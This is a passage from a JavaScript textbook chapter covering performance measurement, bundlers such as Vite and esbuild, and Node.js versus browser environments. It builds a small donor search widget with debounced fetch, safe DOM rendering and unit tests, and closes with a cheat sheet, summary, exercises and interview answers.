### Measuring before optimising

```javascript
const t0 = performance.now();
const result = expensiveFilter(donors);
console.log(`filter took ${(performance.now() - t0).toFixed(2)} ms`);

console.time("render");
renderList(result);
console.timeEnd("render");               // "render: 12.3ms"
```

In Chrome DevTools:

- **Performance** panel: record an interaction and see long tasks, layout, paint and which functions took time.
- **Memory** panel: take a heap snapshot, perform an action several times, take another, and compare; objects that keep growing are leaks. Look for "Detached" DOM nodes.
- **Lighthouse**: an overall report including Core Web Vitals.

For Node.js, run `node --inspect server.js` and open `chrome://inspect` to use the same tools (Chapter 10, Professional Engineering Practices).

> **Key idea:** In real apps, the big wins are almost never micro-optimisations of loops. They are fewer network requests, less JavaScript shipped to the browser, not blocking the main thread, rendering less (virtualised long lists), and cleaning up listeners and timers. Measure first, then fix the largest cost.

> **In one line:** The garbage collector frees what is unreachable, so leaks come from references you forgot to drop, and performance work starts with measuring in DevTools.

## 14.31 Bundlers and tooling

> **The problem it solved:** A modern app has hundreds of source files and thousands of files inside `node_modules`, written in TypeScript and JSX that browsers cannot run, using newer syntax than some browsers support. Sending them as they are would mean thousands of requests and slow pages. **Bundlers** such as **webpack** (2012) and **Rollup** (2015) began combining modules into a few optimised files, and **Babel** (2014, first called 6to5) let developers write modern JavaScript and compile it for older browsers. As projects grew, these JavaScript-based tools became slow, so a new generation was written in faster languages: **esbuild** (Go, 2020), **SWC** (Rust), **Vite** (2020, by Evan You), and **Turbopack** (Rust, by the Next.js team).

### What a build pipeline does

```text
 src/*.tsx, *.ts, *.css, images             node_modules/*
        │                                         │
        └────────────────┬────────────────────────┘
                         ▼
 1. Resolve   follow every import from the entry files to build a module graph
 2. Transform TypeScript/JSX → JavaScript (SWC, esbuild, Babel);
              newer syntax → older syntax if the targets need it
 3. Bundle    combine modules into chunks; split by route ("code splitting")
 4. Optimise  remove unused exports ("tree shaking"), minify, hash file names
 5. Emit      dist/ or .next/ with .js, .css, source maps
                         ▼
          Small, cacheable files the browser downloads
```

| Term | Meaning |
|---|---|
| **Transpiling** | Converting TypeScript/JSX or new syntax into JavaScript the target can run |
| **Bundling** | Combining many modules into fewer files |
| **Tree shaking** | Removing exports that are never imported (works best with ESM) |
| **Code splitting** | Producing several chunks so each page loads only what it needs (dynamic `import()`) |
| **Minification** | Removing whitespace and shortening names to reduce file size |
| **Source map** | A file that maps minified code back to your original source, for readable stack traces |
| **Polyfill** | Code that adds a missing **API** (such as `structuredClone`) to an older environment |
| **HMR** | Hot Module Replacement: updating changed modules in the running page without a reload |

> **Difference:** **transpiling vs polyfilling.** Transpiling rewrites **syntax** the target cannot parse (optional chaining, class fields) into equivalent older syntax, at build time. Polyfilling adds missing **built-in functions or objects** (`Array.prototype.at`, `Promise.withResolvers`) by shipping extra code that defines them at runtime. A build can transpile `a?.b`, but no build step can make `fetch` exist in an old browser without a polyfill.

### The tools you will meet

| Tool | Type | Where you meet it |
|---|---|---|
| **tsc** | TypeScript compiler and type-checker | `npx tsc --noEmit` in CI; compiling NestJS by default |
| **Babel** | Transpiler, written in JavaScript, many plugins | Older projects, React Native, some test setups |
| **SWC** | Transpiler/minifier written in Rust | Built into Next.js; optional fast compiler for NestJS |
| **esbuild** | Bundler and transpiler written in Go | Used inside Vite; fast library and script builds |
| **webpack** | Highly configurable bundler | Older Next.js setups, many existing apps |
| **Rollup** | Bundler focused on clean ESM output | Library builds; Vite production builds |
| **Rolldown** | Rust bundler compatible with Rollup | Being adopted by newer Vite versions |
| **Vite** | Dev server + build tool | React/Vue/Svelte SPAs, Vitest |
| **Turbopack** | Rust bundler for Next.js | The default bundler in recent Next.js versions |

```bash
# A plain JavaScript project with Vite in seconds
npm create vite@latest donor-widget -- --template vanilla
cd donor-widget
npm install
npm run dev        # dev server with HMR at http://localhost:5173
npm run build      # optimised files in dist/
npm run preview    # serve dist/ locally to test the production build
```

> **Difference:** **Vite in development vs production.** In development, Vite serves your source files to the browser as **native ES modules**, transforming each file on request, so starting is nearly instant whatever the project size. For production it **bundles** everything, because many small files load slower over a real network than a few optimised chunks. This is why a bug can occasionally appear only in `npm run build` output, and why you should always test with `npm run preview` before deploying.

> **Common mistake:** Importing a whole library when you need one function, for example `import _ from "lodash"` to use `debounce`. The bundle then includes the entire library. Import the specific function (`import debounce from "lodash/debounce"`), use an ESM version that tree-shakes (`lodash-es`), or write the ten-line function yourself, as in section 14.21. Check bundle size with your framework's analyser before adding heavy dependencies.

> **In one line:** Build tools resolve imports, transpile TypeScript and JSX, bundle, tree-shake and minify, and today's fast ones (esbuild, SWC, Vite, Turbopack) are written in Go or Rust.

> **Looking ahead:** Two trends point to lighter build pipelines. First, a TC39 proposal called "types as comments" would let engines ignore TypeScript-style type annotations, and Node.js already runs simple `.ts` files by stripping them. Second, the tools that remain are being rewritten in Rust: Vite is moving to **Rolldown**, a Rust bundler, and Next.js uses Turbopack. Expect small scripts and servers to run TypeScript with no build step, and expect bundling for large apps to keep getting faster rather than disappearing. What to learn now: what each stage of the pipeline does (resolve, transpile, bundle, tree-shake, minify), because the tool names will change but those stages will not.

## 14.32 JavaScript in Node.js vs the browser

The language is identical. The environment is not.

| | Browser | Node.js |
|---|---|---|
| Global object | `window` (also `globalThis`, `self`) | `global` (also `globalThis`) |
| Page and UI | `document`, DOM, events, `localStorage`, Canvas | None |
| Files, processes, OS | No direct access (security sandbox) | `node:fs`, `node:path`, `node:os`, `node:child_process` |
| Environment and arguments | None | `process.env`, `process.argv` |
| Binary data | `ArrayBuffer`, `Blob`, `Uint8Array` | Those, plus `Buffer` |
| Modules | ESM (`<script type="module">`) | ESM and CommonJS |
| Event loop | Tasks + microtasks + rendering | libuv phases (timers, I/O, `setImmediate`...) + microtasks; also `process.nextTick` |
| Security model | Untrusted code, sandboxed per origin, CORS | Full access to the machine as the running user |
| Shared Web APIs | `fetch`, `URL`, `AbortController`, `setTimeout`, `structuredClone`, `TextEncoder`, `crypto.randomUUID`, `console` | The same (built in since Node 18 or so) |

```javascript
// Code that runs in both: check for features, not for environments
const isBrowser = typeof window !== "undefined" && typeof document !== "undefined";

// Universal APIs: work the same in Chrome and in Node
const id = crypto.randomUUID();
const res = await fetch("https://example.com");
const copy = structuredClone({ at: new Date() });
```

```javascript
// Node-only: read a JSON file next to this module (ESM)
import { readFile } from "node:fs/promises";

const configUrl = new URL("./config.json", import.meta.url);
const config = JSON.parse(await readFile(configUrl, "utf8"));
console.log(process.env.NODE_ENV ?? "development", config);
```

> **Warning:** Never put secrets (database URLs, OpenAI API keys, JWT secrets) in code that runs in the browser. Anything shipped to the browser can be read by anyone with DevTools. In Next.js, only variables prefixed with `NEXT_PUBLIC_` are sent to the browser, by design (Chapter 17). Keep secrets in server code: Route Handlers, Server Components, your NestJS or FastAPI backend.

> **Note:** **Deno** and **Bun** are newer server runtimes. Deno (by Ryan Dahl, Node's creator) is secure by default and supports TypeScript and web standards out of the box. Bun (built on JavaScriptCore) focuses on speed and bundles a package manager, test runner and bundler. Both aim to run most Node.js code. Recent Node.js versions can also run simple `.ts` files directly by stripping the types, without a separate build step.

> **Difference:** **browser JavaScript vs Node.js JavaScript.** Both run the same ECMAScript language, often on the same V8 engine. Browser JavaScript runs untrusted code in a sandbox with access to the page (DOM, events, storage) but not to the computer. Node.js JavaScript runs trusted server code with access to files, processes, the network and environment variables, but has no page. Web-standard APIs such as `fetch`, `URL` and `AbortController` now exist in both.

> **In one line:** The language is the same everywhere, but the browser gives you a page in a sandbox, while Node.js gives you the machine without a page.

## 14.33 Putting it all together: a live donor search widget

We now build a small, framework-free BloodBridge widget that uses most of this chapter: modules, a debounced input, `fetch` with `AbortController` to avoid race conditions, safe DOM rendering, event delegation, `localStorage` for recent searches, `Intl` for formatting and careful error handling. Building it once without React shows you exactly what React and TanStack Query do for you later.

### Project structure

```text
donor-widget/                 npm create vite@latest -- --template vanilla
├── index.html                the page: form, list, status line
├── package.json              "type": "module"; scripts: dev, build, preview
└── src/
    ├── main.js               wiring: events, state, rendering
    ├── api.js                fetch + AbortController + error handling
    ├── format.js             Intl formatters (pure, tested)
    ├── storage.js            recent searches in localStorage
    ├── utils.js              debounce
    └── format.test.js        Vitest unit tests
```

### The page

```html
<!-- index.html -->
<!doctype html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Find a donor</title>
  </head>
  <body>
    <form id="search-form" role="search">
      <label for="group">Blood group</label>
      <select id="group" name="group">
        <option>O-</option><option>O+</option><option>A+</option><option>B+</option>
      </select>
      <label for="city">City</label>
      <input id="city" name="city" autocomplete="off" placeholder="e.g. Gujrat" />
    </form>
    <p id="status" aria-live="polite"></p>
    <ul id="recent" aria-label="Recent searches"></ul>
    <ul id="results"></ul>
    <script type="module" src="/src/main.js"></script>
  </body>
</html>
```

### The modules

```javascript
// src/utils.js
export function debounce(fn, waitMs) {
  let timer;
  return (...args) => {
    clearTimeout(timer);
    timer = setTimeout(() => fn(...args), waitMs);
  };
}
```

```javascript
// src/format.js: pure functions, easy to test
const kmFormatter = new Intl.NumberFormat("en-PK", { maximumFractionDigits: 1 });
const relative = new Intl.RelativeTimeFormat("en", { numeric: "auto" });
const DAY_MS = 24 * 60 * 60 * 1000;

export function formatKm(km) {
  return `${kmFormatter.format(km)} km`;
}

export function formatLastDonation(isoDate, now = Date.now()) {
  const days = Math.round((new Date(isoDate).getTime() - now) / DAY_MS);  // negative = past
  return relative.format(days, "day");
}

export function isEligible(isoDate, now = Date.now()) {
  return now - new Date(isoDate).getTime() >= 90 * DAY_MS;   // BloodBridge 90-day cooldown
}
```

```javascript
// src/api.js
const API_URL = import.meta.env.VITE_API_URL ?? "http://localhost:4000";   // Vite env var
let inFlight;

export async function searchDonors({ group, city }) {
  inFlight?.abort();                                 // cancel the previous search
  inFlight = new AbortController();

  const url = new URL("/donors", API_URL);
  url.searchParams.set("group", group);
  if (city) url.searchParams.set("city", city);

  try {
    const res = await fetch(url, {
      signal: AbortSignal.any([inFlight.signal, AbortSignal.timeout(8000)]),
    });
    if (!res.ok) throw new Error(`Server error (${res.status})`);
    return await res.json();        // [{ id, name, group, city, km, lastDonation }]
  } catch (err) {
    if (err.name === "AbortError") return null;      // superseded: not an error
    if (err.name === "TimeoutError") throw new Error("The server is not responding");
    throw err;
  }
}
```

```javascript
// src/storage.js
const KEY = "bb:recentSearches";

export function getRecent() {
  try {
    const list = JSON.parse(localStorage.getItem(KEY) ?? "[]");
    return Array.isArray(list) ? list : [];          // never trust stored data blindly
  } catch {
    return [];                                       // corrupted value: start fresh
  }
}

export function addRecent(search) {
  const id = `${search.group}|${search.city}`;
  const next = [search, ...getRecent().filter((s) => `${s.group}|${s.city}` !== id)]
    .slice(0, 5);
  localStorage.setItem(KEY, JSON.stringify(next));
  return next;
}
```

```javascript
// src/main.js
import { searchDonors } from "./api.js";
import { debounce } from "./utils.js";
import { formatKm, formatLastDonation, isEligible } from "./format.js";
import { addRecent, getRecent } from "./storage.js";

const form = document.querySelector("#search-form");
const results = document.querySelector("#results");
const recent = document.querySelector("#recent");
const status = document.querySelector("#status");
const { group: groupSelect, city: cityInput } = form.elements;   // controls by name

function renderDonors(donors) {
  const fragment = document.createDocumentFragment();
  for (const d of donors) {
    const li = document.createElement("li");
    li.dataset.id = d.id;

    const name = document.createElement("strong");
    name.textContent = d.name;                       // textContent: safe from XSS

    const meta = document.createElement("span");
    const last = formatLastDonation(d.lastDonation);
    meta.textContent = ` ${d.group} · ${d.city} · ${formatKm(d.km)} · last gave ${last}`;

    const button = document.createElement("button");
    button.type = "button";
    button.dataset.action = "request";
    button.textContent = "Request";
    button.disabled = !isEligible(d.lastDonation);

    li.append(name, meta, " ", button);
    fragment.append(li);
  }
  results.replaceChildren(fragment);
}

function renderRecent(list) {
  recent.replaceChildren(
    ...list.map(({ group, city }) => {
      const li = document.createElement("li");
      const b = document.createElement("button");
      b.type = "button";
      b.dataset.group = group;
      b.dataset.city = city;
      b.textContent = city ? `${group} in ${city}` : group;
      li.append(b);
      return li;
    }),
  );
}

async function runSearch() {
  const search = {
    group: groupSelect.value,
    city: cityInput.value.trim(),
  };
  status.textContent = "Searching…";
  try {
    const donors = await searchDonors(search);
    if (donors === null) return;                     // a newer search replaced this one
    renderDonors(donors);
    status.textContent = `${donors.length} donor(s) found`;
    renderRecent(addRecent(search));
  } catch (err) {
    status.textContent = err instanceof Error ? err.message : "Something went wrong";
  }
}

const debouncedSearch = debounce(runSearch, 300);

form.addEventListener("input", debouncedSearch);                 // typing and select changes
form.addEventListener("submit", (e) => { e.preventDefault(); runSearch(); });

// Event delegation: one listener for every Request button, now and in the future
results.addEventListener("click", (e) => {
  const button = e.target.closest("button[data-action='request']");
  if (!button) return;
  const id = button.closest("[data-id]").dataset.id;
  status.textContent = `Request sent to donor #${id}`;           // call the API here
});

recent.addEventListener("click", (e) => {
  const b = e.target.closest("button[data-group]");
  if (!b) return;
  groupSelect.value = b.dataset.group;
  cityInput.value = b.dataset.city;
  runSearch();
});

renderRecent(getRecent());
```

### Testing the pure parts

```javascript
// src/format.test.js (run with: npx vitest run)
import { describe, expect, it } from "vitest";
import { formatKm, isEligible } from "./format.js";

const DAY = 24 * 60 * 60 * 1000;

describe("format", () => {
  it("formats distances with one decimal", () => {
    expect(formatKm(3.14159)).toBe("3.1 km");
  });

  it("applies the 90-day cooldown", () => {
    const now = Date.parse("2026-11-07T00:00:00Z");
    expect(isEligible(new Date(now - 89 * DAY).toISOString(), now)).toBe(false);
    expect(isEligible(new Date(now - 90 * DAY).toISOString(), now)).toBe(true);
  });
});
```

### How the pieces connect

```text
 user types in #city
        │  "input" event bubbles to <form>
        ▼
 debounce(300 ms) ──► runSearch()
        │
        ▼
 searchDonors()  aborts the previous fetch, starts a new one
        │  GET {VITE_API_URL}/donors?group=O-&city=Gujrat
        ▼
 NestJS API (Chapter 23) ──► PostgreSQL via Prisma (Chapter 31)
        │  JSON array
        ▼
 renderDonors()  builds nodes with textContent, Intl formatting
        │
        ├──► results.replaceChildren(...)   one DOM update
        └──► addRecent() → localStorage → renderRecent()

 click on any "Request" button ──► one delegated listener on #results
```

```bash
npm create vite@latest donor-widget -- --template vanilla
cd donor-widget
# add the files above, then:
echo "VITE_API_URL=http://localhost:4000" > .env.local
npm install -D vitest
npx vitest run           # unit tests for format.js
npm run dev              # try it against your local NestJS API
npm run build && npm run preview
```

> **Real-world example:** This is the same flow the BloodBridge web admin will use in React: debounced input, cancelled stale requests, safe rendering, delegated actions and remembered searches. In Chapter 16 (React) you will rebuild it as components with TanStack Query, and you will recognise what each library feature is doing underneath, because you have now written it by hand.

## JavaScript cheat sheet

| Goal | Code |
|---|---|
| Strict equality | `a === b` (and `value == null` for "null or undefined") |
| Default that respects `0` and `""` | `value ?? fallback` |
| Safe deep property | `res?.data?.donor?.name` |
| Set only if missing | `opts.retries ??= 3` |
| Check for NaN | `Number.isNaN(x)` |
| Convert form input | `Number(input.value)` / `input.valueAsNumber` |
| Copy object / deep copy | `{ ...obj }` / `structuredClone(obj)` |
| Remove a field immutably | `const { secret, ...safe } = obj` |
| Sort numbers without mutating | `arr.toSorted((a, b) => a - b)` |
| Sort strings for humans | `arr.toSorted((a, b) => a.localeCompare(b))` |
| Unique values | `[...new Set(arr)]` |
| Group items | `Object.groupBy(arr, (x) => x.key)` |
| Loop over an object | `for (const [k, v] of Object.entries(obj))` |
| Dictionary with dynamic keys | `new Map()` |
| Run promises in parallel | `await Promise.all([a(), b()])` |
| Keep going if some fail | `await Promise.allSettled(tasks)` |
| Sequential async loop | `for (const x of list) await work(x)` |
| Cancel a fetch | `const c = new AbortController(); fetch(url, { signal: c.signal }); c.abort()` |
| Timeout a fetch | `fetch(url, { signal: AbortSignal.timeout(8000) })` |
| Check HTTP errors | `` if (!res.ok) throw new Error(`HTTP ${res.status}`) `` |
| Safe text in the DOM | `el.textContent = text` |
| Delegated click | `parent.addEventListener("click", (e) => e.target.closest("button"))` |
| Format money | `new Intl.NumberFormat("en-PK", { style: "currency", currency: "PKR" })` |
| Store an instant | `date.toISOString()` (UTC) |
| Error with context | `throw new Error("Could not load", { cause: err })` |

## Chapter summary

- JavaScript is the popular name for **ECMAScript**, standardised by **TC39** with a new edition every year; ES2015 was the big modernisation. Runtime APIs such as the DOM and `fs` are not part of ECMAScript.
- An **engine** (V8, SpiderMonkey, JavaScriptCore) parses, interprets and JIT-compiles code; a **runtime** (browser, Node.js) adds APIs and the event loop.
- There are seven **primitive** types plus **object**. `typeof null` is `"object"`, arrays need `Array.isArray`, and `NaN` needs `Number.isNaN`.
- **Coercion** converts to boolean, number or string by fixed rules. Only eight values are falsy. Use **`===`**; objects are equal only by reference.
- `let` and `const` are block-scoped and live in a **TDZ** until declared; `var` is function-scoped and should not be used. `const` does not freeze objects.
- Names resolve through the **scope chain** set by where code is written. **Closures** keep that chain alive and power counters, memoisation, `once`, debounce and React hooks.
- `this` is decided by the call: `new`, explicit (`call`/`apply`/`bind`), implicit (`obj.fn()`), or default (`undefined` in strict mode). **Arrow functions** take `this` from where they are written.
- Objects support shorthand, computed keys, getters, `Object.entries`/`fromEntries`, `structuredClone`, **`?.`**, **`??`** and logical assignment. **Destructuring**, **spread** and **rest** unpack, expand and gather values.
- Every object has a **prototype**; lookups walk the **prototype chain**. **Classes** are clearer syntax over it, with real `#private` fields and statics.
- Prefer non-mutating array methods (`map`, `filter`, `toSorted`, `with`); always give `sort` a compare function for numbers.
- **Iterables** power `for...of` and spread; **generators** produce values lazily; **async generators** with `for await` handle data over time.
- Use **`Map`** for dynamic dictionaries, **`Set`** for unique values, **`WeakMap`** for metadata that should not prevent garbage collection. **Symbols** are unique keys and hooks such as `Symbol.iterator`.
- **ES modules** are the static standard; **CommonJS** is Node's older system. `"type": "module"`, `.mjs` and `.cjs` decide which a file uses.
- Every `.then` returns a new **promise**. Use `Promise.all` for independent work, `allSettled` when failures are independent, and never `await` inside `forEach`. Unhandled rejections crash Node.
- Throw **`Error` subclasses** with a **`cause`**; never swallow errors.
- The browser runs one **task**, then all **microtasks**, then may **render**. Long tasks freeze the page; chunk work or use a **Web Worker**. **Debounce** waits for silence; **throttle** limits the rate.
- The **DOM** is changed with `createElement`, `textContent` and `append`; `innerHTML` with user data causes **XSS**. Events **capture**, hit the **target**, then **bubble**, which enables **event delegation**.
- **`fetch`** does not reject on HTTP errors: check `res.ok`. **`AbortController`** and `AbortSignal.timeout` cancel requests and prevent race conditions.
- Use **`HttpOnly` cookies** for authentication, `localStorage` for small preferences, `sessionStorage` per tab, **IndexedDB** for large or offline data.
- **JSON** loses dates, `undefined` and `Map`, and throws on `BigInt`. Store dates as **UTC ISO** strings and format with **`Intl`**.
- **Regexes** validate and extract text; anchor patterns and avoid nested quantifiers (**ReDoS**).
- Update data **immutably**; leaks come from forgotten listeners, timers and caches; **measure** with DevTools before optimising.
- Build tools **transpile**, **bundle**, **tree-shake** and **minify**: Vite, esbuild, SWC, Turbopack, webpack, Babel.
- Browser and Node.js share the language and many Web APIs, but the browser is a sandbox with a page and Node has the machine. Never ship secrets to the browser.

## Key terms

| Term | Simple meaning |
|---|---|
| ECMAScript | The official specification of the JavaScript language |
| TC39 | The committee that designs new JavaScript features |
| Engine | The program that runs JavaScript code (V8, SpiderMonkey, JavaScriptCore) |
| Runtime | An engine plus APIs and an event loop (browser, Node.js, Deno, Bun) |
| Primitive | A simple immutable value: string, number, boolean, null, undefined, bigint, symbol |
| Coercion | Automatic conversion of a value from one type to another |
| Falsy / truthy | Values treated as false / true in a condition |
| Strict equality | `===`: same type and value, no conversion |
| Hoisting | Declarations being registered before the code in a scope runs |
| Temporal dead zone | The period before a `let`/`const` line runs, when the variable cannot be used |
| Lexical scope | Visibility decided by where code is written |
| Scope chain | The linked environments searched when looking up a name |
| Closure | A function plus the environment it was created in |
| `this` binding | The object `this` refers to, decided by how a normal function is called |
| Prototype | The object another object links to for inherited properties |
| Prototype chain | The sequence of prototypes searched during property lookup |
| Class | Syntax for constructors, prototype methods and inheritance |
| Private field | A `#name` field only code inside the class can access |
| Destructuring | Unpacking values from arrays or objects into variables |
| Spread / rest | `...` expanding a collection / gathering remaining values |
| Optional chaining | `?.`: stop and return `undefined` if a value is null or undefined |
| Nullish coalescing | `??`: use the right side only if the left is null or undefined |
| Iterable / iterator | An object usable with `for...of` / the object that produces its values |
| Generator | A function (`function*`) that can pause with `yield` and resume |
| Map / Set | A key-value collection with any key type / a collection of unique values |
| WeakMap | A map whose object keys do not prevent garbage collection |
| Symbol | A unique primitive often used as a collision-free property key |
| ES module / CommonJS | The standard `import`/`export` system / Node's older `require` system |
| Tree shaking | Removing unused exports from a bundle |
| Promise | An object for a value that will be available later |
| Microtask / task | A high-priority callback run right after the current code / a callback run one per loop turn |
| Long task | A task over 50 ms that blocks rendering and input |
| Web Worker | A background thread for heavy JavaScript work in the browser |
| Debounce / throttle | Run after calls stop / run at most once per interval |
| DOM | The browser's tree of objects representing the page |
| Event bubbling / capturing | An event travelling up from / down to the target element |
| Event delegation | Handling events for many children with one listener on a parent |
| AbortController | An object that cancels fetches and removes listeners via a signal |
| XSS | Cross-site scripting: attacker code running in your page |
| HttpOnly cookie | A cookie that JavaScript cannot read |
| IndexedDB | The browser's built-in asynchronous database |
| `Intl` | The built-in API for formatting numbers, dates and text by locale |
| ReDoS | A denial of service caused by a slow regular expression |
| Bundler | A tool that combines modules into optimised files for the browser |
| Transpiler | A tool that converts code to another version or language at the same level |
| Polyfill | Code that adds a missing built-in API at runtime |
| Source map | A file that maps built code back to the original source |

## Exercises

1. Predict, then check in Node: `[] + {}`, `"5" * "2"`, `"5" + 2`, `null + 1`, `undefined + 1`, `0 == ""`, `null == 0`, `NaN === NaN`, `Object.is(NaN, NaN)`. Explain each result using the three coercion rules.
2. Write `parseQuantity(input)` that turns a form string into a positive integer or throws a `RangeError` with a clear message. Test it with `"3"`, `" 4 "`, `"2.5"`, `"-1"`, `""` and `"abc"`.
3. Rewrite the `var` loop bug from section 14.5 in two ways that print `[0, 1, 2]`: one with `let`, one with a closure and still using `var`.
4. Write `memoize` that works for functions with **several** arguments (hint: build a key with `JSON.stringify(args)`), and explain one case where that key strategy is wrong.
5. Create an object with a `name` and a `greet` method. Show three ways `this` is lost when the method is passed to `setTimeout`, and fix each one with a different technique (arrow wrapper, `bind`, arrow class field).
6. Implement a tiny version of `new` as a function `construct(Fn, ...args)` using `Object.create` and `Fn.apply`. Test it with the `Donor` constructor from section 14.11.
7. Given an array of 20 donor objects, produce in one chain: available donors within 10 km, grouped by blood group with `Object.groupBy`, each group sorted by distance with `toSorted`. The original array must not change.
8. Write an async generator `pollLocations(deviceId, intervalMs)` that fetches a device's location every `intervalMs` and yields it, and stop it after five values with a `for await` loop and `break`.
9. Write `fetchJson(url, { timeoutMs, retries })` that checks `res.ok`, times out with `AbortSignal.timeout`, retries network errors with exponential backoff, and does **not** retry 4xx responses.
10. Predict the output order of a script that mixes two `setTimeout`s, three promise callbacks (one nested), a `queueMicrotask` and an `async` function with two `await`s. Then run it and explain any difference from your prediction.
11. Build a list of 1,000 items in plain JavaScript where clicking any item's delete button removes it, using **one** event listener. Then make all listeners removable with a single `AbortController`.
12. Format `1250000.5` as Pakistani rupees, a compact number, and with lakh grouping, and format a UTC timestamp in the `Asia/Karachi` time zone in English and in Urdu using `Intl`.
13. Write regexes for a Pakistani mobile number in both `03001234567` and `+923001234567` formats, and for extracting every URL from an SMS. Then create a pattern that is vulnerable to ReDoS, time it on a malicious input, and rewrite it safely.
14. Take the donor widget from section 14.33 and add: an offline cache in IndexedDB (show cached results when `fetch` fails), a Web Worker that sorts 50,000 fake donors by distance without freezing the page, and a production build checked with `npm run preview`.

## Interview questions

> **Interview:** What is the difference between `==` and `===`?

`===` compares value and type without any conversion, so values of different types are never equal. `==` first converts the operands to a common type using the abstract equality rules, which produces results such as `0 == ""` and `[1] == 1` being `true` while `"" == "0"` is `false`. Professional code uses `===` by default because its behaviour is predictable; the one common exception is `value == null`, which is a concise check for both `null` and `undefined`. Objects are compared by reference under both operators.

> **Interview:** Explain closures and give a practical use.

A closure is a function together with the lexical environment in which it was created. Because a function keeps a reference to that environment, it can read and update the outer function's variables even after the outer function has returned. Practical uses include private state (a counter whose value nothing outside can change), memoisation caches, `once` wrappers, and debounce or throttle functions, where the timer variable lives in the closure shared by every call. React hooks rely on closures, which is also why stale closures over old state are a common React bug.

> **Interview:** How is the value of `this` determined in JavaScript?

For normal functions, `this` is determined by how the function is called, checked in order: with `new`, it is the new object; with `call`, `apply` or `bind`, it is the object passed; when called as `obj.method()`, it is `obj`; otherwise it is `undefined` in strict mode or the global object in sloppy mode. Arrow functions do not have their own `this`; they use the `this` of the scope where they were defined, and `bind` cannot change it. This is why passing a method as a callback loses `this`, and why arrow functions or `bind` are used for event handlers.

> **Interview:** What is the prototype chain, and how do ES2015 classes relate to it?

Every object has an internal link to another object, its prototype, or to `null`. When a property is not found on an object, the engine looks it up on the prototype, then that object's prototype, and so on until it reaches `null`. Constructor functions called with `new` create objects whose prototype is the function's `prototype` property, which is where shared methods live. ES2015 classes are mostly syntax over this mechanism: methods are placed on `Class.prototype` and `extends` links prototypes, but classes also add strict mode, mandatory `new`, real `#private` fields and static blocks.

> **Interview:** Explain the event loop, including microtasks and rendering.

JavaScript runs on a single thread with a call stack. The event loop takes one task from a task queue (an event handler, a timer callback, a network callback), runs it until the stack is empty, then runs every queued microtask (promise reactions, `await` continuations, `queueMicrotask`), including any added during that step. In browsers it may then render a frame: run `requestAnimationFrame` callbacks, recalculate styles and layout, and paint. Consequently promise callbacks run before `setTimeout(fn, 0)`, and any long synchronous task or endless chain of microtasks blocks rendering and input.

> **Interview:** What is the difference between `Promise.all`, `Promise.allSettled`, `Promise.race` and `Promise.any`?

`Promise.all` fulfils with an array of results when every promise fulfils, and rejects as soon as any one rejects. `Promise.allSettled` waits for all to settle and returns each outcome as `{ status, value }` or `{ status, reason }`, so one failure does not hide the others. `Promise.race` settles with the first promise to settle, fulfilled or rejected, which suits timeouts. `Promise.any` fulfils with the first promise to fulfil and rejects with an `AggregateError` only if all of them reject, which suits trying several sources and taking the fastest successful one.

> **Interview:** What is event delegation and why is it useful?

Event delegation attaches one listener to a common ancestor instead of one listener per child, relying on the fact that most events bubble up the DOM tree. Inside the handler, `event.target.closest(selector)` finds the relevant child, and data attributes identify which item it represents. It uses less memory, works automatically for elements added later, and avoids having to remove listeners when items are re-rendered. React uses a similar approach internally by listening at the root of the application.

> **Interview:** Why does `fetch` not throw on a 404, and how do you handle errors and cancellation properly?

The `fetch` promise represents the network operation, so it fulfils whenever the server returns any HTTP response, including 404 and 500, and rejects only for network failures, CORS blocks or aborts. Correct code checks `response.ok` or `response.status` and throws or handles errors explicitly, ideally parsing the error body. For cancellation, pass an `AbortController` signal and call `abort()` when the result is no longer needed, such as when a newer search starts, and use `AbortSignal.timeout(ms)` to avoid hanging requests; the rejected error has the name `AbortError` or `TimeoutError`, which you can distinguish from real failures.

> **Interview:** Where should you store an authentication token in a web app, and why?

The safest common choice is an `HttpOnly`, `Secure` cookie with an appropriate `SameSite` attribute, set by the server. JavaScript cannot read an `HttpOnly` cookie, so a cross-site scripting bug or a malicious dependency cannot steal it, and `SameSite` together with CSRF protections limits cross-site misuse. Storing tokens in `localStorage` or `sessionStorage` exposes them to any script running on the page. If an access token must be held in JavaScript, keep it short-lived and in memory only, with a refresh token in an `HttpOnly` cookie.

> **Interview:** What is the difference between ES modules and CommonJS?

ES modules are the standard module system defined by ECMAScript: `import` and `export` are static declarations resolved before the code runs, loading is asynchronous, modules are always in strict mode, exports are live bindings, top-level `await` is allowed, and bundlers can tree-shake unused exports. CommonJS is Node.js's original system: `require` is an ordinary synchronous function that can be called anywhere and returns whatever `module.exports` holds at that moment. In Node, the `"type"` field in `package.json` and the `.mjs` or `.cjs` extension decide which system a file uses, and new code should prefer ES modules.
